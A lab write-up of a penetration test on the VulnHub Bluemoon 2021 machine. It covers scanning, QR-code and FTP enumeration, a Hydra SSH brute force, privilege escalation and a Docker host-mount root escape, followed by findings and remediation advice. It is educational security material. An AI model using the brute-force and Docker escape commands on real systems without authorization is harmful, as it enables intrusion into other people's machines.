# Vulnerability Assessment: VulnHub Bluemoon 2021

## 1. Introduction

This repository documents the Vulnerability Assessment practical conducted on the **Bluemoon 2021** vulnerable virtual machine from VulnHub.

The objective of this assessment is to identify security vulnerabilities, enumerate available services, obtain initial access, perform privilege escalation, and ultimately gain root access to the target machine.

The assessment follows a structured penetration testing methodology involving:

- Network reconnaissance
- Port scanning and service enumeration
- Web enumeration
- QR code analysis
- FTP enumeration
- SSH password brute-force testing
- Privilege escalation
- Root flag identification

The assessment was successfully completed, and root access was obtained on the Bluemoon target machine.

---

## 2. Lab Environment

The assessment was performed using an isolated virtual laboratory environment.

| Component | Description |
|---|---|
| Attacker Machine | Kali Linux |
| Target Machine | Bluemoon 2021 |
| Virtualization Software | Oracle VirtualBox |
| Network Configuration | Host-Only Adapter |
| Network Range | 192.168.56.0/24 |
| Assessment Type | Vulnerability Assessment |

### Tools Used

| Tool | Purpose |
|---|---|
| Netdiscover | Identify active devices on the network |
| Nmap | Discover open ports and running services |
| DIRB | Identify hidden directories and files |
| Wget | Download files from the target web server |
| ZBar | Decode QR code information |
| FTP | Enumerate files on the FTP service |
| Hydra | Perform SSH password brute-force testing |
| SSH | Establish remote access to the target |
| Docker | Demonstrate privilege escalation |

---

## 3. Network Configuration and Discovery

Both Kali Linux and Bluemoon were configured using the same Host-Only Adapter in VirtualBox.

This configuration allowed both virtual machines to communicate through an isolated virtual network.

### 3.1 Network Discovery

Netdiscover was used to identify active devices within the network.

**Command:**

```bash
sudo netdiscover -i eth0 -r 192.168.56.0/24
```

The discovery process identified the following addresses:

| IP Address | Description |
|---|---|
| 192.168.56.1 | Host-Only network interface |
| 192.168.56.100 | Discovered virtual machine |
| 192.168.56.101 | Discovered virtual machine |

The discovered virtual machines were investigated further to identify the Bluemoon target.

**Target IP:** To be confirmed from the target identification scan.

**Evidence:**

![Network Discovery](screenshots/01_network_discovery.png)

---

## 4. Reconnaissance and Port Scanning

After identifying the target machine, Nmap was used to enumerate its available ports and services.

**Command:**

```bash
sudo nmap -sC -sV -p- -T4 <TARGET_IP> -oN nmap_scan.txt
```

### Nmap Options

| Option | Description |
|---|---|
| `-sC` | Execute default Nmap scripts |
| `-sV` | Detect service versions |
| `-p-` | Scan all TCP ports |
| `-T4` | Use faster scan timing |
| `-oN` | Save scan results in normal format |

The scan results were used to identify services that could be investigated further.

**Evidence:**

![Nmap Scan](screenshots/02_nmap_scan.png)

---

## 5. Web Enumeration

After identifying the web service, DIRB was used to discover hidden directories and files hosted on the target web server.

**Command:**

```bash
dirb http://<TARGET_IP>/
```

During enumeration, a hidden directory named `/hidden_text` was discovered.

Further investigation of the directory and its page source revealed a QR code image.

**Discovered Resource:**

```text
/hidden_text
.QR_C0d3.png
```

The QR code was investigated because it could contain information useful for accessing other services.

**Evidence:**

![Web Enumeration](screenshots/03_web_enumeration.png)

---

## 6. QR Code Analysis

The QR code image was downloaded from the target web server using Wget.

**Command:**

```bash
wget http://<TARGET_IP>/.QR_C0d3.png
```

After downloading the image, ZBar was used to decode its contents.

**Command:**

```bash
zbarimg .QR_C0d3.png
```

The decoded QR code revealed FTP login information.

This information was used during the next stage to investigate the FTP service.

**Evidence:**

![QR Code Analysis](screenshots/04_qr_code_analysis.png)

---

## 7. FTP Enumeration

The FTP service was accessed using the FTP command-line client.

**Command:**

```bash
ftp <TARGET_IP>
```

After establishing a connection, the available files were enumerated.

The following files were identified:

```text
information.txt
p_lists.txt
```

Both files were downloaded for further investigation.

**Commands:**

```bash
get information.txt
get p_lists.txt
```

After downloading the files, the FTP session was closed.

```bash
bye
```

The downloaded files provided information that was useful for the SSH password testing stage.

**Evidence:**

![FTP Enumeration](screenshots/05_ftp_enumeration.png)

---

## 8. SSH Password Brute-Force Attack

Hydra was used to perform password brute-force testing against the SSH service.

The username identified during the assessment was:

```text
robin
```

The previously downloaded `p_lists.txt` file was used as the password list.

**Command:**

```bash
hydra -l robin -P p_lists.txt ssh://<TARGET_IP>
```

Hydra tested the passwords against the SSH service and identified valid login credentials.

The discovered credentials were then used to establish an SSH connection.

**SSH Command:**

```bash
ssh robin@<TARGET_IP>
```

Successful authentication provided initial access to the Robin account.

**Evidence:**

![Hydra Attack](screenshots/06_hydra_attack.png)

---

## 9. Privilege Escalation: Robin to Jerry

After obtaining access to the Robin account, further enumeration was performed to identify possible privilege escalation opportunities.

### 9.1 Checking Sudo Permissions

The following command was executed to identify the sudo permissions available to the Robin account.

**Command:**

```bash
sudo -l
```

### 9.2 Investigating the Feedback Script

Further investigation identified the following script:

```text
/home/robin/project/feedback.sh
```

The script was inspected to understand how it handled user input and executed commands.

An insecure implementation in the script provided an opportunity to escalate privileges.

The privilege escalation process was used to obtain access to the Jerry account.

The current user was verified using:

```bash
whoami
id
```

**Result:** Successfully obtained access to the Jerry account.

**Evidence:**

![Robin to Jerry Privilege Escalation](screenshots/07_robin_to_jerry.png)

---

## 10. Privilege Escalation: Jerry to Root

After obtaining access to Jerry, additional system enumeration was performed.

### 10.1 Checking User Groups

The following commands were used to identify the current user's identity and group memberships.

```bash
id
groups
```

The investigation revealed that the user was a member of the Docker group.

Docker group membership can provide highly privileged access to the host system because Docker allows containers to mount and access the host filesystem.

### 10.2 Docker Privilege Escalation

The following command was executed to mount the host filesystem inside an Alpine container.

**Command:**

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

The command performs the following operations:

1. Starts an Alpine Linux container.
2. Mounts the host filesystem at `/mnt`.
3. Uses `chroot` to change the root directory to the mounted filesystem.
4. Opens a shell with access to the host filesystem.

The current user was then verified.

**Command:**

```bash
whoami
```

The output confirmed successful root access.

**Result:** Successfully obtained root privileges.

**Evidence:**

![Jerry to Root Privilege Escalation](screenshots/08_jerry_to_root.png)

---

## 11. Root Flag Capture

After successfully obtaining root access, the root directory was accessed to locate the final flag.

**Commands:**

```bash
cd /root
ls -la
cat root.txt
```

The following root flag was successfully obtained:

```text
Fl4g{r00t-H4ckTh3P14n3t0nc34g41n}
```

### Final Result

| Item | Result |
|---|---|
| Initial Access | Robin |
| Intermediate Access | Jerry |
| Final Access | Root |
| Root Flag | Successfully Captured |

**Evidence:**

![Root Flag](screenshots/09_root_flag.png)

---

## 12. Vulnerability Findings

The assessment identified several security weaknesses that contributed to the successful compromise of the target machine.

| No. | Vulnerability | Description | Risk Level |
|---|---|---|---|
| 1 | Information Disclosure | Sensitive information was exposed through web resources and a QR code. | Medium |
| 2 | FTP Information Exposure | Relevant information and password-list files were accessible through FTP. | Medium |
| 3 | Weak Password | Weak credentials allowed access to the Robin account through SSH. | High |
| 4 | Insecure Script | Improper handling of user input in the feedback script provided a privilege escalation opportunity. | High |
| 5 | Excessive Docker Privileges | Docker group membership allowed escalation to root privileges. | Critical |

*Risk levels are qualitative assessments based on the demonstrated impact in this laboratory environment.*

### 12.1 Security Recommendations

**Information Disclosure**
- Avoid exposing sensitive information through publicly accessible web resources.
- Restrict access to sensitive files and directories.
- Regularly review web server configurations.

**FTP Information Exposure**
- Restrict FTP access to authorized users.
- Avoid storing sensitive information in accessible FTP directories.
- Use SFTP instead of unencrypted FTP.

**Weak Password**
- Enforce strong password policies.
- Use unique and complex passwords.
- Implement login rate limiting and account lockout mechanisms.
- Disable password-based SSH authentication where appropriate.

**Insecure Script**
- Validate and sanitize user input.
- Avoid executing user-controlled input through shell commands.
- Review scripts that execute with elevated privileges.
- Apply the principle of least privilege.

**Excessive Docker Privileges**
- Restrict Docker group membership to trusted administrators.
- Monitor Docker access and container creation.
- Avoid unnecessary privileged container configurations.
- Treat Docker group membership as highly privileged access.

---

## 13. Assessment Summary

The following table summarizes the activities performed throughout the assessment.

| Stage | Activity | Result |
|---|---|---|
| 1 | Network Discovery | Active devices identified |
| 2 | Port Scanning | Target services enumerated |
| 3 | Web Enumeration | Hidden web resources discovered |
| 4 | QR Code Analysis | FTP information obtained |
| 5 | FTP Enumeration | Relevant files downloaded |
| 6 | SSH Password Testing | Robin account accessed |
| 7 | Privilege Escalation | Jerry account accessed |
| 8 | Docker Privilege Escalation | Root access obtained |
| 9 | Flag Capture | Root flag successfully captured |

---

## 14. Conclusion

The Bluemoon 2021 Vulnerability Assessment practical demonstrated how multiple security weaknesses can be chained together to compromise a Linux-based system.

The assessment began with network discovery and port scanning to identify the target machine and its available services.

Further enumeration revealed hidden web resources and a QR code containing useful FTP information. The files obtained through FTP were then used during SSH password testing, which resulted in successful access to the Robin account.

After obtaining initial access, further investigation revealed an insecure script that provided an opportunity to escalate privileges to the Jerry account.

Finally, excessive Docker privileges allowed access to the host filesystem and successful escalation to root.

The successful capture of the root flag demonstrated the impact of combining multiple vulnerabilities within a system.

This practical improved my understanding of reconnaissance, enumeration, service analysis, credential attacks, Linux privilege escalation, and vulnerability assessment methodology.



All activities were performed for educational purposes and to improve practical cybersecurity and vulnerability assessment skills.

The techniques documented in this repository should only be used on systems where explicit authorization has been granted.
